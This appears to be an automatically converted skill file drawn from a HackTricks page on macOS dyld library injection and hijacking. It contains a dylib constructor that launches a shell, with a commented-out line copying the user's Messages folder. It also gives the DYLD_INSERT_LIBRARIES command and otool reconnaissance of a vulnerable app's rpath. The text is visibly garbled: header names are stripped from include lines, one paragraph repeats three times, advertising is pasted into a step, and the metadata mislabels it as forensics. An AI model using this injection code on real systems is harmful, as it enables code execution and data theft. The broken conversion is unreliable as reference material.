---
id: challenge-macos-dyld-hijacking-dyld-insert-libraries-aaec7d
name: macOS Dyld Hijacking & DYLD\ INSERT\ LIBRARIES
description: Library to inject to execute a shell: Binary to attack: Injection:
category: forensics
triggers: [macos dyld hijacking dyld insert libraries, log_analysis, unknown, macos, dyld, hijacking, insert, libraries]
tools: [burpsuite]
artifacts: []
requires: [attachment]
auto: false
trusted: false
priority: 30
network: false
validation: imported
source_playbook: shishirsub10-hacktricks-5595081ac6cd
source_type: challenge
version: 1.0.0
level: technique
depends_on: [forensics-category-overview]
references: [skill:forensics-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# macOS Dyld Hijacking & DYLD\ INSERT\ LIBRARIES

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `shishirsub10-hacktricks-5595081ac6cd.json` (`TECH-BEE6E84F24F6BD4F`)
**Source validation:** `imported`

## When to use

- macOS Dyld Hijacking & DYLD\ INSERT\ LIBRARIES
- log_analysis
- Unknown

## Steps

### 1. DYLD\_INSERT\_LIBRARIES Basic example

Library to inject to execute a shell: Binary to attack: Injection:

```bash
// gcc -dynamiclib -o inject.dylib inject.c

#include 
#include 
#include 
#include 
__attribute__((constructor))

void myconstructor(int argc, const char **argv)
{
    syslog(LOG_ERR, "[+] dylib injected in %s\n", argv[0]);
    printf("[+] dylib injected in %s\n", argv[0]);
    execv("/bin/bash", 0);
    //system("cp -r ~/Library/Messages/ /tmp/Messages/");
}
```

### 2. DYLD\_INSERT\_LIBRARIES Basic example (command 2)

Library to inject to execute a shell: Binary to attack: Injection:

```bash
// gcc hello.c -o hello
#include 

int main()
{
    printf("Hello, World!\n");
    return 0;
}
```

### 3. DYLD\_INSERT\_LIBRARIES Basic example (command 3)

Library to inject to execute a shell: Binary to attack: Injection:

```bash
DYLD_INSERT_LIBRARIES=inject.dylib ./hello
```

### 4. Dyld Hijacking Example

The targeted vulnerable binary is /Applications/VulnDyld.app/Contents/Resources/lib/binary. {% tabs %} {% tab title="entitlements" %} codesign -dv --entitlements :- "/Applications/VulnDyld.app/Contents/Resources/lib/binary" [...]com.apple.security.cs.disable-library-validation[...] {% endtab %} {% tab title="LC_RPATH" %} {% code overflow="wrap" %} {% endtab %} {% tab title="@rpath" %} {% code overflow="wrap" %} {% endtab %} {% endtabs %} With the previous info we know that it's not checking the

```bash
# Check where are the @rpath locations
otool -l "/Applications/VulnDyld.app/Contents/Resources/lib/binary" | grep LC_RPATH -A 2
          cmd LC_RPATH
      cmdsize 32
         path @loader_path/. (offset 12)
--
          cmd LC_RPATH
      cmdsize 32
         path @loader_path/../lib2 (offset 12)
```

### 5. Dyld Hijacking Example (command 2)

The targeted vulnerable binary is /Applications/VulnDyld.app/Contents/Resources/lib/binary. {% tabs %} {% tab title="entitlements" %} codesign -dv --entitlements :- "/Applications/VulnDyld.app/Contents/Resources/lib/binary" [...]com.apple.security.cs.disable-library-validation[...] {% endtab %} {% tab title="LC_RPATH" %} {% code overflow="wrap" %} {% endtab %} {% tab title="@rpath" %} {% code overflow="wrap" %} {% endtab %} {% endtabs %} With the previous info we know that it's not checking the

```bash
# Check librareis loaded using @rapth and the used versions
otool -l "/Applications/VulnDyld.app/Contents/Resources/lib/binary" | grep "@rpath" -A 3
         name @rpath/lib.dylib (offset 24)
   time stamp 2 Thu Jan  1 01:00:02 1970
      current version 1.0.0
compatibility version 1.0.0
# Check the versions
```

### 6. Dyld Hijacking Example (command 3)

The targeted vulnerable binary is /Applications/VulnDyld.app/Contents/Resources/lib/binary. {% tabs %} {% tab title="entitlements" %} codesign -dv --entitlements :- "/Applications/VulnDyld.app/Contents/Resources/lib/binary" [...]com.apple.security.cs.disable-library-validation[...] {% endtab %} {% tab title="LC_RPATH" %} {% code overflow="wrap" %} {% endtab %} {% tab title="@rpath" %} {% code overflow="wrap" %} {% endtab %} {% endtabs %} With the previous info we know that it's not checking the

```bash
pwd
/Applications/VulnDyld.app

find ./ -name lib.dylib
./Contents/Resources/lib2/lib.dylib
```

### 7. Bigger Scale

If you are planing on trying to inject libraries in unexpected binaries you could check the event messages to find out when the library is loaded inside a process (in this case remove the printf and the /bin/bash execution). Learn AWS hacking from zero to hero with htARTE (HackTricks AWS Red Team Expert)! Other ways to support HackTricks: If you want to see your company advertised in HackTricks or download HackTricks in PDF Check the SUBSCRIPTION PLANS! Get the official PEASS & HackTricks swag D

```bash
sudo log stream --style syslog --predicate 'eventMessage CONTAINS[c] "[+] dylib"'
```

## Placeholders to review

`LOG_ERR`, `DYLD_INSERT_LIBRARIES`, `LC_RPATH`, `CONTAINS`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
